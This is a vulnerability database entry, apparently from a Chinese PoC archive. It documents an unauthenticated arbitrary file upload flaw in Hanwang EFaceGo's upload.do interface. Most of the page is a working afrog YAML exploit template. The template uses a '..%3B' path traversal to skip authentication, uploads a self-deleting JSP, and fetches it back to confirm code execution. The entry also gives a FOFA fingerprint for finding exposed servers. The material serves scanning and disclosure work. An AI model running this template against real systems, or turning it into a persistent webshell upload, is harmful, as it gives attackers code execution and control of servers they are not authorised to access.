---
title: 'hanwang-efacego-upload-do-fileupload: 汉王EFaceGo upload.do 任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: 汉王
product: hanwang efacego
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanwang-efacego-upload-do-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/1agVaMt7jBvqyzgiCBHssAEw6CzMSwkQCZgKmoCD9Ue3j9f7AgmPFp1Ays-sKVc_8592WHhVc0DzbCowVE2CB3paARkGmJqreJwcrKO7Q3pWc4ALaVu2ZfswjCMkSzB730Xg8n9_4A
references:
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/page/9
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://zhuanlan.zhihu.com/p/1932214870562047555
- http://update1.hillstonenet.com/support/WAF_Help/en/1070210538.html
---

# hanwang-efacego-upload-do-fileupload: 汉王EFaceGo upload.do 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/1agVaMt7jBvqyzgiCBHssAEw6CzMSwkQCZgKmoCD9Ue3j9f7AgmPFp1Ays-sKVc_8592WHhVc0DzbCowVE2CB3paARkGmJqreJwcrKO7Q3pWc4ALaVu2ZfswjCMkSzB730Xg8n9_4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hanwang efacego
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: icon_hash="1380907357"汉王EFaceGo upload.do 接口存在文件上传漏洞，未经身份攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。

## PoC

```yaml
id: hanwang-efacego-upload-do-fileupload

info:
  name: 汉王EFaceGo upload.do 任意文件上传漏洞
  author: Superhero
  severity: critical
  description: |-
    fofa: icon_hash="1380907357"
    汉王EFaceGo upload.do 接口存在文件上传漏洞，未经身份攻击者可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。
  reference:
    - https://mp.weixin.qq.com/s/pj5IiQZAy_K1QhhHLuShbw
  tags: hanwang,fileupload
  created: 2025/07/08

set:
  username: randomLowercase(6)
  rboundary: randomLowercase(8)
  randombody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /manage/intercom/..%3B/..%3B/manage/resourceUpload/upload.do
      headers:
        User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundary{{rboundary}}
      body: |-
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="file"; filename="{{username}}.jsp"
        Content-Type: image/jpeg

        <% out.println("{{randombody}}"); new java.io.File(application.getRealPath(request.getServletPath())).delete(); %>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 200
    output:
      search: '"(?P<uploadfile>upload/[a-zA-Z0-9-]+\\.jsp)".bsubmatch(response.body)'
      uploadfile: search["uploadfile"]
  r1:
    request:
      method: GET
      path: /manage/operation/{{uploadfile}}
    expression: response.status == 200 && response.body.bcontains(bytes(randombody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_hanwang-efacego-upload-do-fileupload-汉王efacego-upload-do-任意文件上传漏洞.yaml`](../../pocs/2025/2025_hanwang-efacego-upload-do-fileupload-汉王efacego-upload-do-任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hanwang-efacego-upload-do-fileupload.yaml
- https://github.com/kk12-30/2025hvv
- https://adg.csdn.net/694cfdbb5b9f5f31781ac04d.html
- https://cn-sec.com/archives/tag/%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E/page/9
- https://www.greynoise.io/resources/noiseletter-february-2026
- https://zhuanlan.zhihu.com/p/1932214870562047555
- http://update1.hillstonenet.com/support/WAF_Help/en/1070210538.html
